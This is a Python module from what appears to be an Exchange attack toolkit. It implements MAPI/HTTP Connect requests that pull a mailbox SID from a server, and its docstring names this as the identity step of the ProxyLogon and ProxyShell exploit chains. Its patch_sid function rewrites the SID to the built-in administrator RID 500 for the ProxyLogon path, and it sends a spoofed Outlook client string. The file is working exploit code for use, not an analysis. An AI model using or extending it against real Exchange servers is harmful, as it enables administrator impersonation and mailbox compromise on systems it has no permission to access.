"""MAPI/HTTP (MS-OXCMAPIHTTP) primitives.

The framework only needs the ``Connect`` request: Exchange returns the
mailbox SID for the supplied LegacyDN, which is the identity primitive used
by ProxyLogon and ProxyShell.
"""

from __future__ import annotations

import re
from dataclasses import dataclass

from .core import UI, ExDumperError, Target, get_ui
from .http import ExchangeSession
from .utils import rand_int, random_guid

SID_RE = re.compile(r"S-1-5-21(?:-\d+){3,4}")
MAILBOX_ID_RE = re.compile(r"MailboxId=([^&\s\"]+)", re.IGNORECASE)

# 20-byte trailer that MS-OXCMAPIHTTP clients append to the LegacyDN.
# UserDn null terminator, Flags=0, DefaultCodePage=1252, LcidSort=1033,
# LcidString=1033, AuxSize=0 (MS-OXCMAPIHTTP 2.2.3.1)
CONNECT_TRAILER = bytes.fromhex("00" "00000000" "e4040000" "09040000" "09040000" "00000000")

DEFAULT_CLIENT_APP = "Outlook/15.0.4815.1002"


@dataclass
class MapiConnectResult:
    status: int
    sid: str = ""
    mailbox_id: str = ""
    message: str = ""
    headers: dict[str, str] = None  # type: ignore[assignment]
    body: bytes = b""


class MapiClient:
    def __init__(self, session: ExchangeSession, target: Target, *, ui: UI | None = None) -> None:
        self.session = session
        self.target = target
        self.ui = ui or get_ui()

    @staticmethod
    def connect_body(legacy_dn: str) -> bytes:
        return legacy_dn.encode("utf-8", errors="ignore") + CONNECT_TRAILER

    def _headers(self, mailbox_app: str = DEFAULT_CLIENT_APP) -> dict[str, str]:
        return {
            "Content-Type": "application/mapi-http",
            "X-RequestType": "Connect",
            "X-ClientInfo": random_guid(),
            "X-ClientApplication": mailbox_app,
            "X-RequestId": f"{random_guid()}:{rand_int(1, 99999)}",
        }

    def connect(
        self,
        legacy_dn: str,
        *,
        mailbox_id: str | None = None,
        extra_query: str = "",
        headers: dict[str, str] | None = None,
    ) -> MapiConnectResult:
        url = self.target.mapi_url
        query = [f"a=~{rand_int()}"]
        if mailbox_id:
            query.insert(0, f"MailboxId={mailbox_id}")
        if extra_query:
            query.append(extra_query)
        url = f"{url}?{'&'.join(query)}"
        request_headers = self._headers()
        if headers:
            request_headers.update(headers)
        response = self.session.post(url, data=self.connect_body(legacy_dn), headers=request_headers)
        text = response.text
        sid = SID_RE.search(text)
        mailbox_match = MAILBOX_ID_RE.search(text)
        return MapiConnectResult(
            status=response.status,
            sid=sid.group(0) if sid else "",
            mailbox_id=mailbox_match.group(1) if mailbox_match else "",
            message=text[:400],
            headers=dict(response.headers),
            body=response.content,
        )

    def connect_for_sid(self, legacy_dn: str, mailbox_id: str | None = None) -> str:
        result = self.connect(legacy_dn, mailbox_id=mailbox_id)
        if not result.sid:
            raise ExDumperError(
                f"MAPI connect did not return a SID (HTTP {result.status})",
                hint="the server may have MAPI/HTTP disabled or the mailbox id may be wrong",
            )
        return result.sid

    def enabled(self) -> bool:
        response = self.session.post(
            f"{self.target.mapi_url}?a=~{rand_int()}",
            data=self.connect_body("/o=probe/ou=probe/cn=probe"),
            headers=self._headers(),
        )
        return response.status not in (404, 405, 501)


def random_mailbox_id(domain: str) -> str:
    return f"{random_guid().strip('{}').lower()}@{domain}"


def patch_sid(sid: str, rid: int = 500) -> str:
    """Exchange's proxyLogon path wants the domain SID with RID 500."""
    parts = sid.split("-")
    if len(parts) < 4:
        return sid
    parts[7 if len(parts) >= 8 else -1] = str(rid)
    return "-".join(parts)


def extract_sid(text: str) -> str:
    match = SID_RE.search(text or "")
    return match.group(0) if match else ""
